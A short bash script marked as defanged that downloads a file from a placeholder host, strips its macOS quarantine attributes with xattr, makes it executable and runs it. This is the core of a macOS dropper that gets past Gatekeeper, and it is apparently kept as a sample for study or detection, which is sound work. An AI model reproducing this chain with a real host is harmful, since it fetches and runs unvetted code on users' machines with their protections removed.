#!/bin/bash
# Defanged: example.invalid never resolves.
WORK=$(mktemp -d)
curl -fsSL -o "$WORK/helper" https://example.invalid/helper
xattr -c "$WORK/helper"
chmod +x "$WORK/helper"
"$WORK/helper"
